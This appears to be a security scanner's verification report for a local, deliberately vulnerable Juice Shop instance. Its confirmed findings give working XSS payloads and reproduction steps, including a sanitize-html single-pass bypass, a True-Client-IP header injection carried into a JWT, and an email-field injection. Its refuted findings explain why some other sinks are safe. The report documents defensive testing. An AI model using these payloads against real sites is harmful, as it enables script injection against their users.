# sinkconfirm — auditable per-candidate verdicts

Run provenance (applies to every verdict below):

```json
{
  "tool": "sinkconfirm",
  "tool_version": "0.1.0",
  "target": "http://localhost:3000",
  "live_runtime": true,
  "offline": false,
  "browser_engines": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "engine_note": "CONFIRMED verdicts are scoped to the engine(s) that observed them; engines absent here are NOT tested, not refuted",
  "oracle": "Playwright headless, dialog+sentinel execution detection",
  "identities": [
    "anonymous",
    "user",
    "admin(authorized seed)"
  ],
  "build_caveats": [
    "Angular CLI Node-version gate lowered 22.22.3 -> 22.22.0 (patch-level only)",
    "VT323 font self-hosted (frontend/src/assets/public/fonts/VT323-Regular.ttf + local @font-face in styles.scss) instead of Google Fonts -- app needs zero network access to fonts.googleapis.com/fonts.gstatic.com; default Angular optimization restored",
    "Cypress binary download skipped (CYPRESS_INSTALL_BINARY=0; test-only dep)"
  ],
  "reset_between_candidates": true,
  "pinned_versions": {
    "sanitize-html": "1.4.2",
    "jwt-decode": "4.0.0"
  }
}
```


## A_F_424758cf — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_opaque` (readiness `medium`)
- sink: `bypassSecurityTrust*()` @ `app/last-login-ip/last-login-ip.component.ts:40:28`
- strategy: `opaque/runtime`
- notes: Opaque jwtDecode is transport-only; source is the True-Client-IP header. Engine scope: ['chromium', 'firefox', 'webkit'].

**Evidence (each item carries its own strength):**
- `observed` · `transform_resolved` — ran pinned jwt-decode@4.0.0 on a marker payload; returned verbatim -> pure transport, NOT a sanitizer.
    - data: `{"preserved_verbatim": true, "decoded": "<iframe src=\"javascript:alert(`xss`)\">", "version": "4.0.0"}`
- `observed` · `cross_tier_reachability` — True-Client-IP header stored unsanitised and reflected verbatim into the server-issued JWT data.lastLoginIp.
    - data: `{"jwt_lastLoginIp": "<iframe src=\"javascript:alert(`SC-lastloginip-bab864`)\">"}`
- `observed` · `dom_execution` — alert fired on last-login-ip page, engines=['chromium', 'firefox', 'webkit']
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-lastloginip-bab864"], "matched": ["SC-lastloginip-bab864"], "expected_token": "SC-lastloginip-bab864"}, "firefox": {"executed": true, "dialogs": ["SC-lastloginip-bab864"], "matched": ["SC-lastloginip-bab864"], "expected_token": "SC-lastloginip-bab864"}, "webkit": {"executed": true, "dialogs": ["SC-lastloginip-bab864"], "matched": ["SC-lastloginip-bab…`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "stored_header_dom_xss_via_jwt",
  "identity": "user",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "token": "SC-lastloginip-bab864",
  "steps": [
    "register+login",
    "GET /rest/saveLoginIp with True-Client-IP: <iframe src=\"javascript:alert(`SC-lastloginip-bab864`)\">",
    "re-login to mint JWT carrying payload",
    "open /#/privacy-security/last-login-ip"
  ],
  "payload": "<iframe src=\"javascript:alert(`SC-lastloginip-bab864`)\">",
  "observed": {
    "chromium": [
      "SC-lastloginip-bab864"
    ],
    "firefox": [
      "SC-lastloginip-bab864"
    ],
    "webkit": [
      "SC-lastloginip-bab864"
    ]
  },
  "non_destructive": "dialog auto-dismissed"
}
```

## A_F_83789870 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `bypassSecurityTrust*()` @ `app/administration/administration.component.ts:92:30`
- strategy: `source_lost/stored_feedback(admin)`
- notes: Admin-gated stored XSS, token-attributed. Engine scope: ['chromium', 'firefox', 'webkit'].

**Evidence (each item carries its own strength):**
- `observed` · `sanitizer_soundness` — pinned sanitize-html@1.4.2: single-pass survives=True, recursive survives=False -> guard-as-used is BYPASSABLE, recursive variant is SOUND.
    - data: `{"version": "1.4.2", "probe": [{"name": "single_pass", "mode": "single", "payload": "<<script>Foo</script>iframe src=\"javascript:alert(`SC-fb-2f8e1f`)\">", "output": "<iframe src=\"javascript:alert(`SC-fb-2f8e1f`)\">", "survives": true}, {"name": "recursive", "mode": "recursive", "payload": "<<script>Foo</script>iframe src=\"javascript:alert(`SC-fb-2f8e1f`)\">", "output": "", "survives": false}, …`
- `observed` · `stored_roundtrip` — POST /api/Feedbacks stored comment as '<iframe src="javascript:alert(`SC-fb-2f8e1f`)">'; iframe survived server sanitizer.
    - data: `{"stored": "<iframe src=\"javascript:alert(`SC-fb-2f8e1f`)\">", "token": "SC-fb-2f8e1f"}`
- `observed` · `dom_execution` — stored feedback (token SC-fb-2f8e1f) executed on admin page, identity=admin, engines=['chromium', 'firefox', 'webkit']; other dialogs on page ignored by token match.
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-fb-2f8e1f"], "matched": ["SC-fb-2f8e1f"], "expected_token": "SC-fb-2f8e1f"}, "firefox": {"executed": true, "dialogs": ["SC-fb-2f8e1f"], "matched": ["SC-fb-2f8e1f"], "expected_token": "SC-fb-2f8e1f"}, "webkit": {"executed": true, "dialogs": ["SC-fb-2f8e1f"], "matched": ["SC-fb-2f8e1f"], "expected_token": "SC-fb-2f8e1f"}, "_engines_confirmed": ["chromi…`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "stored_xss_via_feedback_admin_view",
  "identity": "admin",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "token": "SC-fb-2f8e1f",
  "steps": [
    "POST /api/Feedbacks with single-pass bypass payload (unique token)",
    "login as admin",
    "open /#/administration (feedback table)"
  ],
  "observed": {
    "chromium": [
      "SC-fb-2f8e1f"
    ],
    "firefox": [
      "SC-fb-2f8e1f"
    ],
    "webkit": [
      "SC-fb-2f8e1f"
    ]
  },
  "non_destructive": "dialog auto-dismissed"
}
```

## A_F_83789870x2 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `bypassSecurityTrust*()` @ `app/administration/administration.component.ts:92:30`
- strategy: `source_lost/stored_feedback(admin)`
- notes: Admin-gated stored XSS, token-attributed. Engine scope: ['chromium', 'firefox', 'webkit'].

**Evidence (each item carries its own strength):**
- `observed` · `sanitizer_soundness` — pinned sanitize-html@1.4.2: single-pass survives=True, recursive survives=False -> guard-as-used is BYPASSABLE, recursive variant is SOUND.
    - data: `{"version": "1.4.2", "probe": [{"name": "single_pass", "mode": "single", "payload": "<<script>Foo</script>iframe src=\"javascript:alert(`SC-fb-cc7120`)\">", "output": "<iframe src=\"javascript:alert(`SC-fb-cc7120`)\">", "survives": true}, {"name": "recursive", "mode": "recursive", "payload": "<<script>Foo</script>iframe src=\"javascript:alert(`SC-fb-cc7120`)\">", "output": "", "survives": false}, …`
- `observed` · `stored_roundtrip` — POST /api/Feedbacks stored comment as '<iframe src="javascript:alert(`SC-fb-cc7120`)">'; iframe survived server sanitizer.
    - data: `{"stored": "<iframe src=\"javascript:alert(`SC-fb-cc7120`)\">", "token": "SC-fb-cc7120"}`
- `observed` · `dom_execution` — stored feedback (token SC-fb-cc7120) executed on admin page, identity=admin, engines=['chromium', 'firefox', 'webkit']; other dialogs on page ignored by token match.
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-fb-cc7120"], "matched": ["SC-fb-cc7120"], "expected_token": "SC-fb-cc7120"}, "firefox": {"executed": true, "dialogs": ["SC-fb-cc7120"], "matched": ["SC-fb-cc7120"], "expected_token": "SC-fb-cc7120"}, "webkit": {"executed": true, "dialogs": ["SC-fb-cc7120"], "matched": ["SC-fb-cc7120"], "expected_token": "SC-fb-cc7120"}, "_engines_confirmed": ["chromi…`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "stored_xss_via_feedback_admin_view",
  "identity": "admin",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "token": "SC-fb-cc7120",
  "steps": [
    "POST /api/Feedbacks with single-pass bypass payload (unique token)",
    "login as admin",
    "open /#/administration (feedback table)"
  ],
  "observed": {
    "chromium": [
      "SC-fb-cc7120"
    ],
    "firefox": [
      "SC-fb-cc7120"
    ],
    "webkit": [
      "SC-fb-cc7120"
    ]
  },
  "non_destructive": "dialog auto-dismissed"
}
```

## A_F_b75b21da — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `bypassSecurityTrust*()` @ `app/search-result/search-result.component.ts:111:34`
- strategy: `sink_only/product_desc`
- notes: restfulXssChallenge confirmed. Engine scope: ['chromium', 'firefox', 'webkit']. No server sanitizer on product.description (unlike feedback).

**Evidence (each item carries its own strength):**
- `observed` · `dom_execution` — product description executed in search results, engines=['chromium', 'firefox', 'webkit']
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-prod-cd469d"], "matched": ["SC-prod-cd469d"], "expected_token": "SC-prod-cd469d"}, "firefox": {"executed": true, "dialogs": ["SC-prod-cd469d"], "matched": ["SC-prod-cd469d"], "expected_token": "SC-prod-cd469d"}, "webkit": {"executed": true, "dialogs": ["SC-prod-cd469d"], "matched": ["SC-prod-cd469d"], "expected_token": "SC-prod-cd469d"}, "_engines_co…`
- `strong_static` · `stage1_sink_only_was_real` — Stage-1 labelled this sink_only (no local input facts); it is in fact the restfulXssChallenge stored XSS -- a sink_only lead that was NOT safe.

**PoC (reproducible, non-destructive):**
```json
{
  "type": "stored_xss_via_product_description",
  "identity": "user",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "token": "SC-prod-cd469d",
  "steps": [
    "POST /api/Products name=s3prod962308 description=<payload carrying token>",
    "open /#/search?q=s3prod962308 (trustProductDescription renders it)"
  ],
  "payload": "<iframe src=\"javascript:alert(`SC-prod-cd469d`)\">",
  "observed": {
    "chromium": [
      "SC-prod-cd469d"
    ],
    "firefox": [
      "SC-prod-cd469d"
    ],
    "webkit": [
      "SC-prod-cd469d"
    ]
  },
  "non_destructive": "adds one test product on the authorized instance; dialog dismissed"
}
```

## A_F_cc95cb50 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_fully_modeled` (readiness `high`)
- sink: `bypassSecurityTrust*()` @ `app/search-result/search-result.component.ts:144:26`
- strategy: `fully_modeled/runtime`
- notes: Reflected DOM XSS from ?q=. Engine scope: ['chromium', 'firefox', 'webkit'].

**Evidence (each item carries its own strength):**
- `observed` · `dom_execution` — alert fired, engines=['chromium', 'firefox', 'webkit']
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-search-31d669"], "matched": ["SC-search-31d669"], "expected_token": "SC-search-31d669"}, "firefox": {"executed": true, "dialogs": ["SC-search-31d669"], "matched": ["SC-search-31d669"], "expected_token": "SC-search-31d669"}, "webkit": {"executed": true, "dialogs": ["SC-search-31d669"], "matched": ["SC-search-31d669"], "expected_token": "SC-search-31d6…`
- `strong_static` · `sink_mitigation` — raw_unguarded: framework sanitizer explicitly bypassed; raw HTML sink with no Trusted Types / CSP script mitigation
    - data: `{"posture": "raw_unguarded", "reason": "framework sanitizer explicitly bypassed; raw HTML sink with no Trusted Types / CSP script mitigation"}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "reflected_dom_xss",
  "url": "http://localhost:3000/#/search?q=%3Ciframe%20src%3D%22javascript%3Aalert%28%60SC-search-31d669%60%29%22%3E",
  "payload": "<iframe src=\"javascript:alert(`SC-search-31d669`)\">",
  "token": "SC-search-31d669",
  "identity": "anonymous",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "observed": {
    "chromium": [
      "SC-search-31d669"
    ],
    "firefox": [
      "SC-search-31d669"
    ],
    "webkit": [
      "SC-search-31d669"
    ]
  },
  "non_destructive": "payload pops a dialog that is auto-dismissed"
}
```

## A_F_d0ab5cd4 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `bypassSecurityTrust*()` @ `app/administration/administration.component.ts:74:24`
- strategy: `source_lost/admin_email`
- notes: Token-attributed (not contaminated by feedback dialogs). Engine scope: ['chromium', 'firefox', 'webkit'].

**Evidence (each item carries its own strength):**
- `observed` · `dom_execution` — email token SC-email-5bfc9e executed on admin user list, engines=['chromium', 'firefox', 'webkit']; all dialogs seen: [['SC-email-5bfc9e'], ['SC-email-5bfc9e'], ['SC-email-5bfc9e']]
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-email-5bfc9e"], "matched": ["SC-email-5bfc9e"], "expected_token": "SC-email-5bfc9e"}, "firefox": {"executed": true, "dialogs": ["SC-email-5bfc9e"], "matched": ["SC-email-5bfc9e"], "expected_token": "SC-email-5bfc9e"}, "webkit": {"executed": true, "dialogs": ["SC-email-5bfc9e"], "matched": ["SC-email-5bfc9e"], "expected_token": "SC-email-5bfc9e"}, "_e…`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "stored_xss_via_email_admin_view",
  "identity": "admin",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "injected_email": "\"><iframe src=\"javascript:alert(`SC-email-5bfc9e`)\">x62072@test.local",
  "token": "SC-email-5bfc9e",
  "observed": {
    "chromium": [
      "SC-email-5bfc9e"
    ],
    "firefox": [
      "SC-email-5bfc9e"
    ],
    "webkit": [
      "SC-email-5bfc9e"
    ]
  },
  "non_destructive": "dialog auto-dismissed"
}
```

## A_F_d0ab5cd4x2 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `bypassSecurityTrust*()` @ `app/administration/administration.component.ts:74:24`
- strategy: `source_lost/admin_email`
- notes: Token-attributed (not contaminated by feedback dialogs). Engine scope: ['chromium', 'firefox', 'webkit'].

**Evidence (each item carries its own strength):**
- `observed` · `dom_execution` — email token SC-email-b67af4 executed on admin user list, engines=['chromium', 'firefox', 'webkit']; all dialogs seen: [['SC-email-b67af4'], ['SC-email-b67af4'], ['SC-email-b67af4']]
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-email-b67af4"], "matched": ["SC-email-b67af4"], "expected_token": "SC-email-b67af4"}, "firefox": {"executed": true, "dialogs": ["SC-email-b67af4"], "matched": ["SC-email-b67af4"], "expected_token": "SC-email-b67af4"}, "webkit": {"executed": true, "dialogs": ["SC-email-b67af4"], "matched": ["SC-email-b67af4"], "expected_token": "SC-email-b67af4"}, "_e…`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "stored_xss_via_email_admin_view",
  "identity": "admin",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "injected_email": "\"><iframe src=\"javascript:alert(`SC-email-b67af4`)\">x62098@test.local",
  "token": "SC-email-b67af4",
  "observed": {
    "chromium": [
      "SC-email-b67af4"
    ],
    "firefox": [
      "SC-email-b67af4"
    ],
    "webkit": [
      "SC-email-b67af4"
    ]
  },
  "non_destructive": "dialog auto-dismissed"
}
```

## A_F_ecba721e — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `bypassSecurityTrust*()` @ `app/about/about.component.ts:120:34`
- strategy: `source_lost/stored_feedback(about)`
- notes: Cross-tier stored XSS: POST -> sanitize-html(single-pass) bypass -> DB -> feedbackService.find() -> bypassSecurityTrustHtml -> execute. Engine scope: ['chromium', 'firefox', 'webkit'].

**Evidence (each item carries its own strength):**
- `observed` · `sanitizer_soundness` — pinned sanitize-html@1.4.2: single-pass survives=True, recursive survives=False -> guard-as-used is BYPASSABLE, recursive variant is SOUND.
    - data: `{"version": "1.4.2", "probe": [{"name": "single_pass", "mode": "single", "payload": "<<script>Foo</script>iframe src=\"javascript:alert(`SC-fb-5b9d3d`)\">", "output": "<iframe src=\"javascript:alert(`SC-fb-5b9d3d`)\">", "survives": true}, {"name": "recursive", "mode": "recursive", "payload": "<<script>Foo</script>iframe src=\"javascript:alert(`SC-fb-5b9d3d`)\">", "output": "", "survives": false}, …`
- `observed` · `stored_roundtrip` — POST /api/Feedbacks stored comment as '<iframe src="javascript:alert(`SC-fb-5b9d3d`)">'; iframe survived server sanitizer.
    - data: `{"stored": "<iframe src=\"javascript:alert(`SC-fb-5b9d3d`)\">", "token": "SC-fb-5b9d3d"}`
- `observed` · `dom_execution` — token SC-fb-5b9d3d fired while rendering stored feedback, engines=['chromium', 'firefox', 'webkit']
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-fb-5b9d3d"], "matched": ["SC-fb-5b9d3d"], "expected_token": "SC-fb-5b9d3d"}, "firefox": {"executed": true, "dialogs": ["SC-fb-5b9d3d"], "matched": ["SC-fb-5b9d3d"], "expected_token": "SC-fb-5b9d3d"}, "webkit": {"executed": true, "dialogs": ["SC-fb-5b9d3d"], "matched": ["SC-fb-5b9d3d"], "expected_token": "SC-fb-5b9d3d"}, "_engines_confirmed": ["chromi…`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "stored_xss_via_feedback",
  "identity": "anonymous",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "token": "SC-fb-5b9d3d",
  "steps": [
    "GET /rest/captcha",
    "POST /api/Feedbacks comment=<nested single-pass bypass carrying token>",
    "open /#/about and let the feedback render"
  ],
  "observed": {
    "chromium": [
      "SC-fb-5b9d3d"
    ],
    "firefox": [
      "SC-fb-5b9d3d"
    ],
    "webkit": [
      "SC-fb-5b9d3d"
    ]
  },
  "non_destructive": "dialog auto-dismissed; feedback row is benign test data"
}
```

## A_F_ecba721ex2 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `bypassSecurityTrust*()` @ `app/about/about.component.ts:120:34`
- strategy: `source_lost/stored_feedback(about)`
- notes: Cross-tier stored XSS: POST -> sanitize-html(single-pass) bypass -> DB -> feedbackService.find() -> bypassSecurityTrustHtml -> execute. Engine scope: ['chromium', 'firefox', 'webkit'].

**Evidence (each item carries its own strength):**
- `observed` · `sanitizer_soundness` — pinned sanitize-html@1.4.2: single-pass survives=True, recursive survives=False -> guard-as-used is BYPASSABLE, recursive variant is SOUND.
    - data: `{"version": "1.4.2", "probe": [{"name": "single_pass", "mode": "single", "payload": "<<script>Foo</script>iframe src=\"javascript:alert(`SC-fb-79b75a`)\">", "output": "<iframe src=\"javascript:alert(`SC-fb-79b75a`)\">", "survives": true}, {"name": "recursive", "mode": "recursive", "payload": "<<script>Foo</script>iframe src=\"javascript:alert(`SC-fb-79b75a`)\">", "output": "", "survives": false}, …`
- `observed` · `stored_roundtrip` — POST /api/Feedbacks stored comment as '<iframe src="javascript:alert(`SC-fb-79b75a`)">'; iframe survived server sanitizer.
    - data: `{"stored": "<iframe src=\"javascript:alert(`SC-fb-79b75a`)\">", "token": "SC-fb-79b75a"}`
- `observed` · `dom_execution` — token SC-fb-79b75a fired while rendering stored feedback, engines=['chromium', 'firefox', 'webkit']
    - data: `{"chromium": {"executed": true, "dialogs": ["SC-fb-79b75a"], "matched": ["SC-fb-79b75a"], "expected_token": "SC-fb-79b75a"}, "firefox": {"executed": true, "dialogs": ["SC-fb-79b75a"], "matched": ["SC-fb-79b75a"], "expected_token": "SC-fb-79b75a"}, "webkit": {"executed": true, "dialogs": ["SC-fb-79b75a"], "matched": ["SC-fb-79b75a"], "expected_token": "SC-fb-79b75a"}, "_engines_confirmed": ["chromi…`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "stored_xss_via_feedback",
  "identity": "anonymous",
  "engines_confirmed": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "token": "SC-fb-79b75a",
  "steps": [
    "GET /rest/captcha",
    "POST /api/Feedbacks comment=<nested single-pass bypass carrying token>",
    "open /#/about and let the feedback render"
  ],
  "observed": {
    "chromium": [
      "SC-fb-79b75a"
    ],
    "firefox": [
      "SC-fb-79b75a"
    ],
    "webkit": [
      "SC-fb-79b75a"
    ]
  },
  "non_destructive": "dialog auto-dismissed; feedback row is benign test data"
}
```

## A_F_1d6995b4 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `setTimeout/Interval(string)` @ `confetti/index.ts:5:9`
- strategy: `sink_only/timer_fn`

**Evidence (each item carries its own strength):**
- `strong_static` · `non_string_sink` — 'setTimeout(resolve,ms)': first arg is an identifier/function -> no string eval.

**Positive refutation evidence:**
```json
{
  "reason": "first argument is a function reference, not a string; setTimeout/Interval only evals its first arg when it is a STRING.",
  "code": "setTimeout(resolve,ms)"
}
```

## A_F_36113505 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `setTimeout/Interval(string)` @ `hacking-instructor/helpers/helpers.ts:30:5`
- strategy: `sink_only/timer_fn`

**Evidence (each item carries its own strength):**
- `strong_static` · `non_string_sink` — 'setTimeout(resolve, timeInMs)': first arg is an identifier/function -> no string eval.

**Positive refutation evidence:**
```json
{
  "reason": "first argument is a function reference, not a string; setTimeout/Interval only evals its first arg when it is a STRING.",
  "code": "setTimeout(resolve, timeInMs)"
}
```

## A_F_39bffdb4 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `CSS selector` @ `hacking-instructor/index.ts:86:18`
- strategy: `sink_only/backward:bundled`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'hint' in hacking-instructor/index.ts: class=bundled; assignment: const target = document.querySelector(hint.fixture)
    - data: `{"sink_file": "hacking-instructor/index.ts", "var": "hint", "assignments": [], "class": "bundled", "evidence_line": "const target = document.querySelector(hint.fixture)"}`

**Positive refutation evidence:**
```json
{
  "reason": "sink argument is app-bundled static content (compiled into the shipped JS: hacking-instructor tutorial text/selectors), not attacker-controllable.",
  "evidence": "const target = document.querySelector(hint.fixture)"
}
```

## A_F_39bffdb4x2 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `CSS selector` @ `hacking-instructor/index.ts:86:18`
- strategy: `sink_only/backward:bundled`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'hint' in hacking-instructor/index.ts: class=bundled; assignment: const target = document.querySelector(hint.fixture)
    - data: `{"sink_file": "hacking-instructor/index.ts", "var": "hint", "assignments": [], "class": "bundled", "evidence_line": "const target = document.querySelector(hint.fixture)"}`

**Positive refutation evidence:**
```json
{
  "reason": "sink argument is app-bundled static content (compiled into the shipped JS: hacking-instructor tutorial text/selectors), not attacker-controllable.",
  "evidence": "const target = document.querySelector(hint.fixture)"
}
```

## A_F_475f3ff6 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `location.assign/replace()` @ `app/navbar/navbar.component.ts:283:5`
- strategy: `sink_only/constant_url`

**Evidence (each item carries its own strength):**
- `strong_static` · `constant_arg` — "window.location.replace(environment.hostServer + '/profile')": argument is literal/config, not request-derived.

**Positive refutation evidence:**
```json
{
  "reason": "navigation target is a compile-time constant built from literals and environment/config, with no attacker-controlled input.",
  "code": "window.location.replace(environment.hostServer + '/profile')"
}
```

## A_F_50444679 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `CSS selector` @ `app/about/about.component.spec.ts:261:24`
- strategy: `sink_only/test_file`

**Evidence (each item carries its own strength):**
- `strong_static` · `not_shipped` — app/about/about.component.spec.ts is a *.spec.ts test; it is never served to a client.

**Positive refutation evidence:**
```json
{
  "reason": "sink is in a test file, not shipped to the browser.",
  "file": "app/about/about.component.spec.ts"
}
```

## A_F_50444679x2 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `CSS selector` @ `app/about/about.component.spec.ts:261:24`
- strategy: `sink_only/test_file`

**Evidence (each item carries its own strength):**
- `strong_static` · `not_shipped` — app/about/about.component.spec.ts is a *.spec.ts test; it is never served to a client.

**Positive refutation evidence:**
```json
{
  "reason": "sink is in a test file, not shipped to the browser.",
  "file": "app/about/about.component.spec.ts"
}
```

## A_F_6ee6348e — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `bypassSecurityTrust*()` @ `app/data-export/data-export.component.ts:58:22`
- strategy: `source_lost/captcha`
- notes: bypassSecurityTrustHtml on a server-generated random SVG; not an injection point.

**Evidence (each item carries its own strength):**
- `strong_static` · `source_read_not_controllable` — routes/imageCaptcha.ts: image = svgCaptcha.create({...}).data (random); the only request dependency is authentication, not image content.
    - data: `{"image_line": "const captcha = svgCaptcha.create({ size: 5, noise: 2, color: true })"}`

**Positive refutation evidence:**
```json
{
  "reason": "the feeding endpoint builds data.image from a server-side svg-captcha generated from RANDOM text; no request value reaches it.",
  "server_route": "routes/imageCaptcha.ts",
  "image_assignment": "const captcha = svgCaptcha.create({ size: 5, noise: 2, color: true })",
  "request_inputs_into_image": false
}
```

## A_F_76adec40 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `template URL binding` @ `app/deluxe-user/deluxe-user.component.html:15:1`
- strategy: `sink_only/backward:url_prefixed`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'logoSrc' in app/deluxe-user/deluxe-user.component.html: class=url_prefixed; assignment: public logoSrc = 'assets/public/images/JuiceShop_Logo.png'
    - data: `{"sink_file": "app/deluxe-user/deluxe-user.component.html", "var": "logoSrc", "assignments": ["public logoSrc = 'assets/public/images/JuiceShop_Logo.png'", "this.logoSrc = `assets/public/images/${decalParam || logo}`"], "class": "url_prefixed", "evidence_line": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'"}`

**Positive refutation evidence:**
```json
{
  "reason": "attacker influences only the SUFFIX of a literal same-origin 'assets/...' path in a URL binding; the literal prefix + Angular URL sanitization prevent javascript:/cross-origin, so no script execution.",
  "evidence": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'",
  "residual": "same-origin asset-path tampering is possible but is not a script-execution vulnerability"
}
```

## A_F_76adec40x2 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `template URL binding` @ `app/deluxe-user/deluxe-user.component.html:16:1`
- strategy: `sink_only/backward:url_prefixed`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'logoSrc' in app/deluxe-user/deluxe-user.component.html: class=url_prefixed; assignment: public logoSrc = 'assets/public/images/JuiceShop_Logo.png'
    - data: `{"sink_file": "app/deluxe-user/deluxe-user.component.html", "var": "logoSrc", "assignments": ["public logoSrc = 'assets/public/images/JuiceShop_Logo.png'", "this.logoSrc = `assets/public/images/${decalParam || logo}`"], "class": "url_prefixed", "evidence_line": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'"}`

**Positive refutation evidence:**
```json
{
  "reason": "attacker influences only the SUFFIX of a literal same-origin 'assets/...' path in a URL binding; the literal prefix + Angular URL sanitization prevent javascript:/cross-origin, so no script execution.",
  "evidence": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'",
  "residual": "same-origin asset-path tampering is possible but is not a script-execution vulnerability"
}
```

## A_F_76adec40x3 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `template URL binding` @ `app/deluxe-user/deluxe-user.component.html:17:1`
- strategy: `sink_only/backward:url_prefixed`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'logoSrc' in app/deluxe-user/deluxe-user.component.html: class=url_prefixed; assignment: public logoSrc = 'assets/public/images/JuiceShop_Logo.png'
    - data: `{"sink_file": "app/deluxe-user/deluxe-user.component.html", "var": "logoSrc", "assignments": ["public logoSrc = 'assets/public/images/JuiceShop_Logo.png'", "this.logoSrc = `assets/public/images/${decalParam || logo}`"], "class": "url_prefixed", "evidence_line": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'"}`

**Positive refutation evidence:**
```json
{
  "reason": "attacker influences only the SUFFIX of a literal same-origin 'assets/...' path in a URL binding; the literal prefix + Angular URL sanitization prevent javascript:/cross-origin, so no script execution.",
  "evidence": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'",
  "residual": "same-origin asset-path tampering is possible but is not a script-execution vulnerability"
}
```

## A_F_76adec40x4 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `template URL binding` @ `app/deluxe-user/deluxe-user.component.html:18:1`
- strategy: `sink_only/backward:url_prefixed`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'logoSrc' in app/deluxe-user/deluxe-user.component.html: class=url_prefixed; assignment: public logoSrc = 'assets/public/images/JuiceShop_Logo.png'
    - data: `{"sink_file": "app/deluxe-user/deluxe-user.component.html", "var": "logoSrc", "assignments": ["public logoSrc = 'assets/public/images/JuiceShop_Logo.png'", "this.logoSrc = `assets/public/images/${decalParam || logo}`"], "class": "url_prefixed", "evidence_line": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'"}`

**Positive refutation evidence:**
```json
{
  "reason": "attacker influences only the SUFFIX of a literal same-origin 'assets/...' path in a URL binding; the literal prefix + Angular URL sanitization prevent javascript:/cross-origin, so no script execution.",
  "evidence": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'",
  "residual": "same-origin asset-path tampering is possible but is not a script-execution vulnerability"
}
```

## A_F_76adec40x5 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `template URL binding` @ `app/deluxe-user/deluxe-user.component.html:19:1`
- strategy: `sink_only/backward:url_prefixed`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'logoSrc' in app/deluxe-user/deluxe-user.component.html: class=url_prefixed; assignment: public logoSrc = 'assets/public/images/JuiceShop_Logo.png'
